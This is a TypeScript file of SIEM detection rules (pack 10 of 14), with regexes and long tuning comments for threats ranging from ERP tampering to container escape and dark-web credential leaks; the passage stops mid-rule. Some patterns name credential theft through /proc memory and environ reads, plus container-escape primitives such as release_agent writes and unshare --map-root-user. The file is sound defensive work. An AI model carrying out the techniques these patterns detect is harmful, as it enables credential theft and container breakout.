/**
 * ExSIEM Out-of-Box Rules — pack 10 of 14.
 *
 * MECHANICALLY SPLIT from server/outOfBoxRules.ts: every entry below is
 * byte-verbatim from the original OUT_OF_BOX_RULES array. Order is
 * load-bearing — resolveRuleLibrary merges duplicate names by FIRST-SEEN
 * order across the concatenated packs — so do not reorder entries or packs.
 * The packs are concatenated, in numeric order, in server/outOfBoxRules.ts.
 */
import type { SeedRule } from "./types";

export const RULES_PACK10: SeedRule[] = [
  // ── Industry Vertical - Manufacturing ────────────────────────────────────
  {
    name: "Manufacturing ERP Production Data Tampering",
    description: "Detects unauthorized modifications to manufacturing ERP production orders or BOM.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(manufacturing.*ERP.*production.*tamper|BOM.*bill.*materials.*modify.*unauth|production.*order.*change.*unauth|SAP.*manufacturing.*data.*tamper|MES.*production.*data.*modify.*unauth)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Impact",
    alertTitle: "Manufacturing ERP Production Data Unauthorized Tampering",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565.001"],
  },
  {
    name: "Quality Control System Data Manipulation",
    description: "Detects tampering with quality control data in manufacturing environments.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(QC.*data.*manipulate|quality.*control.*system.*tamper|inspection.*record.*modify.*unauth|manufacturing.*quality.*data.*alter|defect.*data.*hide.*manipulate)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Impact",
    alertTitle: "Manufacturing Quality Control Data Manipulation",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565"],
  },

  // ── Industry Vertical - Legal & Law Firms ────────────────────────────────
  {
    name: "Legal Case Management System Unauthorized Access",
    description: "Detects unauthorized access to legal case management systems containing privileged information.",
    ruleType: "pattern_match",
    conditions: [
      // Was `legal.*case.*management.*unauth`. A legal DMS is identifiable by
      // product — iManage, NetDocuments, Clio, Filevine, Worldox, ProLaw,
      // Relativity — and the detectable event is a bulk export or mass download,
      // not the word "unauthorized". An attorney opening their own matter stays
      // quiet.
      { field: "message", operator: "regex", value: "(?i)((Clio|Filevine|NetDocuments|iManage|Worldox|ProLaw|Relativity)[^\\n]{0,60}(bulk[\\s_-]?(export|download)|unauthori[sz]|mass[\\s_-]?download)|(matter|case)[\\s_-]?(file|document)[^\\n]{0,40}(bulk|mass)[^\\n]{0,20}(export|download)|attorney[\\s_-]?client[^\\n]{0,40}privileg\\w{0,3}[^\\n]{0,40}(unauthori[sz]|export|denied))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Collection",
    alertTitle: "Legal Case Management System Unauthorized Access",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1213"],
  },

  // ── Industry Vertical - Education ────────────────────────────────────────
  {
    name: "Exam System Integrity Attack",
    description: "Detects attacks targeting online exam systems for cheating or data theft.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(exam.*system.*attack.*integrity|online.*proctoring.*bypass|test.*platform.*cheat.*detect|exam.*answer.*access.*unauth|assessment.*system.*tamper)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Impact",
    alertTitle: "Online Exam System Integrity Attack",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565"],
  },

  // ── Industry Vertical - Retail & E-Commerce ───────────────────────────────
  {
    name: "E-Commerce Cart Data Skimming (Magecart)",
    description: "Detects Magecart-style payment card skimming scripts injected into e-commerce checkout.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence, and absorbs "Credit Card Data Skimming Detected" --
      // two prose chains for one technique, found by the evidence audit before either
      // was touched. A skimmer is a script that should not be on the checkout page,
      // and the browser itself reports it: a Content-Security-Policy violation naming
      // the host it tried to reach, or a subresource-integrity mismatch on a script
      // that changed underneath the page.
      { field: "message", operator: "regex", value: "(?i)(\\bmagecart\\b|(CSP|content-security-policy)[^\\n]{0,60}(report|violation)[^\\n]{0,90}(checkout|payment|cart|billing)|subresource[\\s_-]?integrity[^\\n]{0,50}(mismatch|fail)[^\\n]{0,70}(checkout|payment|script)|(checkout|cart|payment|billing)[^\\n]{0,80}(script[\\s_-]?tag|<script|inline[\\s_-]?script)[^\\n]{0,70}(inject|unexpected|unknown[\\s_-]?(host|origin)|not[\\s_-]allow)|(card|\\bcvv\\b|\\bpan\\b)[^\\n]{0,30}(keylog|skim|harvest)[^\\n]{0,40}(form|checkout|\\bdom\\b))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Collection",
    alertTitle: "Magecart Web Card Skimmer Detected on E-Commerce Site",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1185"],
  },
  {
    name: "Inventory System Manipulation for Fraud",
    description: "Detects manipulation of inventory systems to hide theft or conduct fraud.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(inventory.*system.*manipulate.*fraud|stock.*count.*modify.*unauth|retail.*inventory.*tamper|POS.*inventory.*adjust.*unauthori[sz]ed|warehouse.*inventory.*fraud.*detect)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Impact",
    alertTitle: "Inventory System Manipulation - Fraud Indicator",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565.001"],
  },

  // ── Industry Vertical - Insurance ────────────────────────────────────────
  {
    name: "Insurance Claims System Fraud",
    description: "Detects fraudulent claim submissions or manipulation in insurance management systems.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(insurance.*claim.*fraud.*detect|claim.*management.*system.*manipulate|fraudulent.*claim.*submit.*detect|Guidewire.*claim.*fraud|insurance.*system.*claim.*tamper)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Impact",
    alertTitle: "Insurance Claims System Fraud Detection",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565.001"],
  },
  {
    name: "Actuarial Data Unauthorized Access",
    description: "Detects unauthorized access to sensitive actuarial and risk assessment data.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(actuarial.*data.*unauth.*access|risk.*model.*data.*steal|insurance.*rating.*data.*unauth|underwriting.*data.*exfil|actuarial.*model.*access.*unauthori[sz]ed)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Collection",
    alertTitle: "Actuarial/Insurance Risk Data Unauthorized Access",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1213"],
  },

  // ── Industry Vertical - Media & Entertainment ─────────────────────────────

  // ── Advanced Threat Detection - Kernel Telemetry ─────────────────────────
  {
    name: "Kernel Credential Access via /proc",
    description: "Detects reading of process credentials via /proc filesystem for privilege escalation.",
    ruleType: "pattern_match",
    conditions: [
      // REWRITTEN ONTO WHAT THE RECORD SAYS. auditd names the path: `/proc/1842/mem`. Reading another process's memory through /proc IS the credential access; the rule asked the log to also say `credential read`.
      // DET-20: a process reading its own /proc/<pid>/environ is self-inspection. environ now counts when a
      // generic reader (cat, strings, grep, gdb, python…) pulls it or credential material is named beside it.
      { field: "message", operator: "regex", value: "(?i)(/proc/[0-9]{1,7}/mem\\b|(?:\\b(?:cat|strings|xxd|od|head|tail|grep|perl|gdb)\\b|python[0-9.]{0,4})[^\\n]{0,200}/proc/[0-9]{1,7}/environ\\b|/proc/[0-9]{1,7}/environ\\b[^\\n]{0,160}(?:password|passwd|secret|token|credential|harvest|dump|AWS_SECRET|API_KEY)|key[\\s:=\\\"]{1,4}[\\\"']?proc_mem_read|/proc/kcore\\b|/proc/[0-9]{1,7}/maps[^\\n]{0,60}(?:dump|credential|harvest)|proc[^\\n]{0,20}mem[^\\n]{0,20}(?:dump|scrape|harvest))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Credential Access",
    alertTitle: "Credential Access via /proc Filesystem",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1003"],
  },
  {
    name: "eBPF Program Loaded - Potential Rootkit",
    description: "Detects unusual eBPF program loads that may indicate rootkit or covert monitoring.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(eBPF.*program.*load.*suspicious|BPF.*load.*rootkit|eBPF.*covert.*monitor|bpftool.*prog.*load.*unauth|eBPF.*hook.*syscall.*rootkit|arch=c000003e syscall=321 success=yes[^\\n]{0,300}exe=\\\"(?:/tmp/|/dev/shm/|/var/tmp/|/home/|/root/))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Suspicious eBPF Program Load - Possible Rootkit",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1014"],
  },
  {
    name: "Namespace Escape on Linux",
    description:
      "The KERNEL-PRIMITIVE half of container escape: a write to a cgroup release_agent or notify_on_release, an unshare that maps the caller to root or builds a mount+pid namespace, or a read through /proc/1/root into PID 1's filesystem. Its twin 'Container Runtime Escape Detected' holds the runtime half — named CVEs, runc, nsenter, container/docker breakout wording — and this rule excludes those tokens, so a line carrying both raises one alert rather than two. Splitting them is what makes both patterns fit the shape gate's length limit; a rejected pattern ships enabled and never runs.",
    ruleType: "pattern_match",
    conditions: [
      // WHAT THIS REPLACED, and why every branch of it was dead. The rule shipped
      // as `linux.*namespace.*escape|container.*namespace.*breakout|unshare.*ns
      // .*escape|user.*namespace.*privesc|pivot_root.*namespace.*escape` — five
      // prose chains, each demanding that a kernel or auditd record narrate the
      // attack in English and in that word order. It never could. Probed against
      // the real evidence it names, the rule missed all of it: an auditd EXECVE
      // of `unshare --mount --pid --fork`, a write to `notify_on_release`, and a
      // `pivot_root` record all passed it silently, because none of them contains
      // the word "escape". A rule that names a technique and cannot match that
      // technique's log is worse than no rule — it occupies the slot.
      //
      // `pivot_root` is deliberately NOT carried over, and that is a judgement
      // rather than an oversight: every container runtime calls pivot_root on
      // every container start, so the syscall alone cannot separate a breakout
      // from Tuesday. The retired rule only "covered" it by also demanding the
      // word "escape", which is what made it dead. Better to leave the gap
      // visible than to fill it with something that fires on every launch.
      { field: "message", operator: "regex", value: "(?i)(cgroup[^\\n]{0,24}(release_agent|notify_on_release)|namespace[^\\n]{0,16}(escape|breakout)|unshare[^\\n]{0,40}(--map-root-user|--mount[^\\n]{0,16}--pid|--pid[^\\n]{0,16}--mount)|unshare\\s+-[a-z]{0,4}r|/proc/1/root)" },
      // `--map-root-user` (or its short form `-r`), or mount+pid together — NOT a
      // bare `--user`. Unprivileged user namespaces are how rootless podman,
      // bubblewrap and systemd-nspawn work; `unshare --user` is their ordinary
      // operation and a decoy written against it fired this pattern in an earlier
      // draft. Mapping yourself to root is the part that buys privilege.
      //
      // The exclusion keeps the two lanes disjoint. Without it
      // `container_escape write to /sys/fs/cgroup/memory/release_agent` matches
      // BOTH rules — the runtime lane on "container escape" and this one on
      // release_agent — and one breakout becomes two criticals.
      { field: "message", operator: "not_regex", value: "(?i)(CVE-\\d{4}-\\d{4,7}|\\brunc\\b|nsenter|(container|docker)[^\\n]{0,24}(escape|breakout))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Privilege Escalation",
    alertTitle: "Linux Namespace Escape from Container/Sandbox",
    mitreTactics: ["TA0004"],
    mitreTechniqueIds: ["T1611"],
  },
  {
    name: "seccomp Profile Bypass in Container",
    description: "Detects attempts to bypass seccomp security profiles in containerized environments.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(seccomp.*bypass.*container|seccomp.*profile.*unconfined|seccomp.*disabled.*container|seccomp.*syscall.*allow.*all|container.*seccomp.*bypass)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Container seccomp Security Profile Bypass",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1562.001"],
  },

  // ── Threat Intelligence - Dark Web Monitoring ────────────────────────────
  {
    name: "Corporate Credentials Found on Dark Web",
    description: "Detects alert from dark web monitoring service finding corporate credentials for sale.",
    ruleType: "pattern_match",
    conditions: [
      // Restored to credentials only, and given the exclusion it always needed.
      // A draft folded "company data for sale" and brand mentions in while
      // retiring a prose rule; running it showed "Darkweb Mention of Company
      // Assets" -- critical, PROVEN, built for source code, database dumps and
      // access-broker listings -- firing on the same forum post, so the
      // retirement was repointed there and the fold reverted. Checking that
      // with a benign line then exposed something older: the vendor branch
      // matched a SpyCloud WEEKLY DIGEST reading "no new breach records matched
      // acme.com". A report saying nothing was found contains every word a
      // report saying something was found contains, and this rule had no way to
      // tell them apart. The second condition is that way. It is a separate
      // not_regex rather than a lookahead because a negative lookahead placed
      // after an unbounded gap excludes nothing, which is a defect this library
      // has shipped before. Its first draft was refused by isSafeRegexShape for
      // a nested quantifier -- an optional group wrapping a `+` -- which is the
      // gate doing exactly its job: that shape is where catastrophic
      // backtracking comes from, and a rejected condition is dropped SILENTLY
      // at runtime, leaving a rule enabled and matching nothing. It is flat
      // now. And its zero-count branch was written as \\b0, which the efficacy
      // gate immediately failed: in the timestamp 11:36:00 there is a word
      // boundary before the second zero, and fourteen characters later comes
      // "recordedfuture" -- so "0 ... record" matched, and a real combo-list
      // finding was excluded by its own clock. The zero now has to be a
      // standalone count, not a digit inside a time.
      { field: "message", operator: "regex", value: "(?i)((SpyCloud|Recorded[\\s_-]?Future|Flashpoint|Intel471|Constella|DeHashed|\\bHIBP\\b)[^\\n]{0,80}(breach|credential|exposure|password)|(dark[\\s_-]?web|underground|combo[\\s_-]?list|stealer[\\s_-]?log)[^\\n]{0,60}(credential|password|corporate|employee|account)|(credential|password)[^\\n]{0,40}(exposed|leaked|for sale)[^\\n]{0,40}(dark[\\s_-]?web|breach|paste)|breach_name|plaintext password recovered)" },
      { field: "message", operator: "not_regex", value: "(?i)(\\bno\\b[^\\n]{0,14}(breach|credential|exposure|match|record|result|hit)|(?<![:\\d])0\\s[^\\n]{0,8}(breach|credential|match|record|result)|none[^\\n]{0,10}(found|matched|detected)|nothing[^\\n]{0,8}(new|found)|clean[^\\n]{0,4}(digest|report))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 60,
    outputSeverity: "critical",
    outputCategory: "Credential Access",
    alertTitle: "Corporate Credentials Found on Dark Web",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1589.001"],
  },
  {
    name: "Corporate Data Posted on Ransomware Leak Site",
    description: "Detects notification from threat intel of corporate data posted on ransomware leak sites.",
    ruleType: "pattern_match",
    conditions: [
      // Absorbs "Ransomware Group Leak Site Activity", a prose chain for the
      // same event. The gap it exposed is that a list of ransomware brands goes
      // stale faster than anything else in a detection library: ALPHV/BlackCat,
      // Play, Royal and Rhysida were all missing, and Royal became BlackSuit
      // while this rule sat unchanged. The generic leak-site and
      // double-extortion branches are what actually carry this rule over time;
      // the brand list is a convenience that needs re-reading every few months.
      { field: "message", operator: "regex", value: "(?i)((leak|extortion|shame)[\\s_-]?(site|blog|portal)[^\\n]{0,60}(post|publish|listed|victim|company)|(LockBit|Cl0p|\\bClop\\b|BlackBasta|Akira|RansomHub|BianLian|Medusa|Qilin|INC Ransom|ALPHV|BlackCat|BlackSuit|Rhysida|\\bPlay\\b[\\s_-]?ransom|Royal[\\s_-]?ransom|Hunters[\\s_-]?International)[^\\n]{0,60}(leak[\\s_-]?site|victim|publish|post|listed)|double[\\s_-]?extortion[^\\n]{0,40}(post|publish|leak)|\\.onion[^\\n]{0,60}(victim|leak|publish))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 60,
    outputSeverity: "critical",
    outputCategory: "Exfiltration",
    alertTitle: "Corporate Data Posted on Ransomware Dark Web Leak Site",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1567"],
  },

  // ── Advanced Persistent Threat - Full Kill Chain ─────────────────────────
  {
    name: "Initial Access → Discovery → Lateral Movement Chain",
    description: "Detects post-exploitation pattern from initial access through discovery to lateral movement.",
    ruleType: "sequence",
    conditions: [
      // All three conditions were conclusion-shaped AND ANDed across the whole
      // record, so the rule needed a product to narrate the entire kill chain in
      // one line. It now reads what a correlation engine actually emits: ordered
      // stage wording, or three ATT&CK tactic ids in one summary.
      { field: "message", operator: "regex", value: "(?i)((initial[\\s_-]?access|first[\\s_-]?access)[^\\n]{0,40}(\\bdiscovery|\\benumerat|\\brecon)[^\\n]{0,60}(\\blateral|\\bpivot|remote[\\s_-]?exec)|(\\bdiscovery|\\benumerat)[^\\n]{0,40}(lateral[\\s_-]?move|\\bpivot)[^\\n]{0,60}(new[\\s_-]?host|second[\\s_-]?host)|attack[\\s_-]?chain[^\\n]{0,30}(\\bstage|\\bstep)[\\s_-]?[2-9]|kill[\\s_-]?chain[^\\n]{0,20}(\\bprogress|\\badvanc)|(TA000[1-9])[^\\n]{0,60}(TA000[1-9])[^\\n]{0,60}(TA000[1-9]))" },
      // ITS LAST BRANCH READS THREE MITRE TACTIC IDS IN ONE LINE, and a threat
      // briefing is a document that lists tactic IDs. Probed: "Q3 threat
      // briefing covering TA0001 initial access, TA0007 discovery and TA0008
      // lateral movement" raised this CRITICAL. The rule is meant to read an
      // EDR's own multi-tactic detection summary — which the same probe showed
      // it does — so the fix is to exclude the documents, not the branch.
      { field: "message", operator: "not_regex", value: "(?i)(threat[\\s_-]?(briefing|bulletin|advisory|report|intel\\w{0,7}[\\s_-]?(report|brief))|\\bnewsletter\\b|\\bwebinar\\b|\\bdigest\\b|training\\s+(?:module|course|material|campaign)|security\\s+awareness|\\bwhitepaper\\b|\\bblog\\s+post\\b)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 180,
    outputSeverity: "critical",
    outputCategory: "Lateral Movement",
    alertTitle: "Full Post-Compromise Chain: Initial Access → Discovery → Lateral Movement",
    mitreTactics: ["TA0008"],
    mitreTechniqueIds: ["T1021"],
  },

  // ── Security Posture & Hygiene Monitoring ─────────────────────────────────
  // WITHDRAWN: "Default Password in Use on Network Device". Five prose chains —
  // `default.*password.*network.*device`, `cisco.*default.*enable.*password`,
  // `network.*device.*factory.*cred.*auth` — needing a switch to state, in one
  // free-text line and in that word order, that the password it just accepted was
  // the factory one.
  //
  // It was also a duplicate. `Default Credentials Used on Network Device` claims
  // the same technique at the same severity and does it properly: it reads a
  // default password visibly accepted (`password=admin`), a factory account name
  // nobody deploys on purpose (`ubnt`, `cisco`, `dahua`, the numeric Hikvision
  // accounts), or the device's own "default password" verdict. Measured on
  // `Accepted password for ubnt from 203.0.113.9`, that rule fires and this one
  // does not. Declared in RETIRED_RULE_NAMES.
  {
    name: "Exposed RDP Port on Internet",
    description: "Detects internet-facing RDP (port 3389) connections from public IP addresses.",
    ruleType: "threshold",
    conditions: [
      // WHAT THIS REPLACED: five prose chains asking a firewall to editorialise —
      // `remote.*desktop.*internet.*exposed`, `public.*IP.*3389.*inbound`. A
      // firewall writes an interface, two addresses, a port and a verdict, and it
      // has no opinion about what is on the internet. Measured MISS against the
      // whole library on a real inbound ACCEPT to 3389.
      //
      // Three facts, so three conditions: the port, the verdict, and — as a
      // NEGATION — that the source is not one of the private ranges. Those ranges
      // are defined by RFC 1918 and 3927, not by the customer, so this is the one
      // externality test that needs no guess about whose network it is. That
      // matters here: exposing RDP to the internet is how a small business gets
      // ransomware, while RDP from inside the office is how its administrator
      // does the job.
      //
      // A DROPPED inbound attempt stays quiet on purpose. The port being probed
      // is not the port being exposed; the firewall refusing it is the control
      // working, and the brute-force rules own the attempts.
      { field: "message", operator: "regex", value: "(?i)((\\bDPT=|\\bdport[=:\\s]|\\bdst[_-]?port[=:\\s]|destination[_\\s-]?port[=:\\s]{1,3})3389\\b|:3389\\b)" },
      { field: "message", operator: "regex", value: "(?i)(\\bACCEPT\\b|\\bALLOW(ED)?\\b|\\bpermit(ted)?\\b|\\bbuilt\\b[^\\n]{0,24}connection|\\bestablished\\b)" },
      { field: "message", operator: "not_regex", value: "(?i)\\bsrc(?:_?ip)?[=:\\s]{1,3}\"?(10\\.|127\\.|192\\.168\\.|169\\.254\\.|172\\.(1[6-9]|2[0-9]|3[01])\\.)" },
    ],
    ruleLogic: { threshold: 5, groupBy: "src_ip" },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "Initial Access",
    alertTitle: "Internet-Exposed RDP Port Receiving Connections",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1133"],
  },
  {
    name: "Admin Interface Exposed to Internet",
    description: "Detects administrative interfaces (Kubernetes, Elasticsearch, Redis) exposed to internet.",
    ruleType: "pattern_match",
    conditions: [
      // Nothing writes "admin panel internet facing" as a sentence. What DOES
      // exist is a config auditor (Prowler, AWS Config, Nessus) reporting an
      // ingress rule of 0.0.0.0/0 against a management port, and a firewall
      // review saying the same. Port 443 open to the world is a web server and
      // stays out; 22, 3389, 5985, 9200, 6379 and friends do not.
      { field: "message", operator: "regex", value: "(?i)((\\bmanagement|\\badmin|\\bmgmt)[^\\n]{0,24}(\\binterface|\\bconsole|\\bpanel|\\bport|\\bendpoint)[^\\n]{0,60}(\\bexposed|\\breachable|\\bopen|\\baccessible)[^\\n]{0,40}(\\binternet|0\\.0\\.0\\.0/0|::/0|\\bpublic|\\bany)|0\\.0\\.0\\.0/0[^\\n]{0,60}(:|port\\s*)(22|23|3389|5985|8443|9200|6379|27017|2375|5601|10000|161)\\b|(security\\s?group|firewall rule)[^\\n]{0,60}0\\.0\\.0\\.0/0[^\\n]{0,60}(\\bssh|\\brdp|\\bwinrm|\\badmin|\\bmgmt))" },
      // The rule had NO negation and fired on its own remediation. Measured
      // while probing the firewall rewrite next door: `iptables: -D INPUT -s
      // 0.0.0.0/0 -p tcp --dport 3389 -j ACCEPT removed by root` is the exposure
      // being CLOSED, and it satisfies the second branch exactly as the `-A`
      // form does — `0.0.0.0/0`, then `--dport 3389` inside the 60-character
      // window. Closing the hole raised a critical named for the hole.
      { field: "message", operator: "not_regex", value: "(?i)(-D\\s+(INPUT|FORWARD|OUTPUT)|\\bno\\s+access-list|revoke[\\s_-]?security|\\brevoked\\b|\\bremoved\\b|\\bremediat\\w{0,3}|\\bno longer\\b|\\bPASS\\b|\\bcompliant\\b)" },
    ],
    ruleLogic: { threshold: 3, groupBy: "src_ip" },
    timeWindowMinutes: 10,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "Administrative Interface Exposed to Internet",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1190"],
  },
  {
    name: "Unpatched System Targeted by Known Exploit",
    description: "Detects active exploitation of unpatched vulnerabilities on tracked unpatched systems.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. This rule's value is the CONJUNCTION -- an exploit
      // attempt against a host that is actually vulnerable to it -- and the products
      // that can state both do: an IPS naming the CVE and a scanner or EDR saying the
      // host is missing the patch. Either half alone is already covered elsewhere.
      //
      // The not_regex is the whole difference between this rule and noise. `vulnerable`
      // is a substring of `not vulnerable`, so a first draft fired on an IPS line
      // reporting a blocked attempt against a PATCHED host -- the exact opposite of
      // what the rule is for, on 100 of 100 samples.
      { field: "message", operator: "regex", value: "(?i)((IPS|IDS|\\bWAF\\b|signature)[^\\n]{0,60}CVE-[0-9]{4}-[0-9]{4,7}[^\\n]{0,80}(vulnerab|unpatch|missing[\\s_-]?(patch|KB))|CVE-[0-9]{4}-[0-9]{4,7}[^\\n]{0,70}(exploit|attempt)[^\\n]{0,70}(unpatch|missing[\\s_-]?(patch|KB)|vulnerable[\\s_-]?host|no[\\s_-]?mitigation))" },
      { field: "message", operator: "not_regex", value: "(?i)(not[\\s_-]vulnerable|non-?vulnerable|host[\\s_-]patched|already[\\s_-]patch|not[\\s_-]affected|remediated|patch[^\\n]{0,20}present|no[\\s_-]longer[\\s_-]vulnerable)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "Unpatched System Actively Exploited by Known CVE",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1190"],
  },

  // ── Transportation & Logistics ───────────────────────────────────────────────
  {
    name: "Fleet Telematics System Unauthorized Access",
    description: "Detects unauthorized access to vehicle fleet telematics platforms that could allow remote vehicle tracking or control.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(fleet.*telematics.*unauthori[sz]ed|vehicle.*tracking.*API.*abuse|GPS.*fleet.*credential.*invalid|telematics.*platform.*brute|fleet.*management.*unauthori[sz]ed.*login|OBD.*remote.*access.*alert)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "Unauthorized Access",
    alertTitle: "Fleet Telematics Unauthorized Access",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1078"],
  },
  {
    name: "Rail SCADA Network Intrusion Detected",
    description: "Detects intrusion attempts against railway SCADA systems controlling signaling, switching, or traction power.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence, and given something a log can contain. As with the
      // wind-farm rule, a SCADA record does not say "railway" -- but rail signalling
      // has its own standards, and their names are in the data: CBTC for metro train
      // control, ERTMS/ETCS for mainline, EULYNX for interfaces, RaSTA for the
      // safety protocol underneath. A command to a point machine or an interlocking,
      // judged unauthorised, is the finding.
      { field: "message", operator: "regex", value: "(?i)((CBTC|ERTMS|\\bETCS\\b|EULYNX|RaSTA|interlocking|axle[\\s_-]?counter|\\bbalise\\b)[^\\n]{0,60}(unauthori[sz]ed|tamper|inject|spoof|manipulat|rogue)|(railway|\\brail\\b)[^\\n]{0,40}(signall?ing|traction|SCADA)[^\\n]{0,50}(unauthori[sz]ed|intrusion|tamper|rogue)|(point|switch)[\\s_-]?machine[^\\n]{0,40}(command|throw)[^\\n]{0,40}(unauthori[sz]ed|unexpected))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "ICS/OT",
    alertTitle: "Rail SCADA Intrusion Attempt",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1489"],
  },
{
    name: "Port/Maritime Logistics System Compromise",
    description: "Detects compromise of port management systems, cargo tracking, or vessel traffic services.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(port.*management.*unauthori[sz]ed|cargo.*tracking.*tamper|vessel.*traffic.*system.*intrusion|maritime.*SCADA.*alert|AIS.*spoof|berth.*management.*unauthori[sz]ed|container.*tracking.*system.*compromise)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "ICS/OT",
    alertTitle: "Maritime Port System Compromise Detected",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565"],
  },
  {
    name: "Logistics Supply Chain Tracking Manipulation",
    description: "Detects manipulation of logistics tracking systems that could mask theft or diversion of shipments.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(shipment.*tracking.*tamper|logistics.*data.*modified.*unauthori[sz]ed|package.*status.*altered.*anomaly|supply.*chain.*tracking.*injection|waybill.*unauthori[sz]ed.*update|freight.*system.*unauthori[sz]ed.*modify)" },
    ],
    ruleLogic: { threshold: 3 },
    timeWindowMinutes: 15,
    outputSeverity: "high",
    outputCategory: "Data Manipulation",
    alertTitle: "Logistics Tracking System Manipulation",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565.001"],
  },

  // ── Pharmaceutical & Life Sciences ───────────────────────────────────────────
  {
    name: "Clinical Trial Data Unauthorized Access",
    description: "Detects unauthorized access to clinical trial management systems or patient trial data.",
    ruleType: "pattern_match",
    conditions: [
      // REWRITTEN ONTO WHAT THE RECORD SAYS. Medidata/Oracle state the export type, the subject count, the site scope and the blinding flag. The rule wanted the words 'clinical trial unauthorized access'.
      { field: "message", operator: "regex", value: "(?i)(clinical.*trial.*unauthori[sz]ed.*access|CTMS.*unauthori[sz]ed|trial.*data.*exfil|EDC.*system.*unauthori[sz]ed|clinical.*study.*data.*breach|(?:Subject(?:Data|Casebook)Export|SubjectExport)[^\\n]{0,160}subjects[\\s:=\\\"]{1,4}\\d{3,}|(?:Subject(?:Data|Casebook)Export)[^\\n]{0,160}site[\\s:=\\\"]{1,4}ALL\\b|action[\\s:=\\\"]{1,4}VIEW[^\\n]{0,90}blinded[\\s:=\\\"]{1,4}true)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 10,
    outputSeverity: "critical",
    outputCategory: "Data Exfiltration",
    alertTitle: "Clinical Trial Data Breach Attempt",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1041"],
  },
  {
    name: "Drug Formula Intellectual Property Theft",
    description: "Detects access to proprietary drug formulation databases or compound libraries indicative of IP theft.",
    ruleType: "pattern_match",
    conditions: [
      // REWRITTEN ONTO WHAT THE RECORD SAYS. An ELN states the entity type and the count; a LIMS states the row count and the table. Neither writes 'drug formula download'.
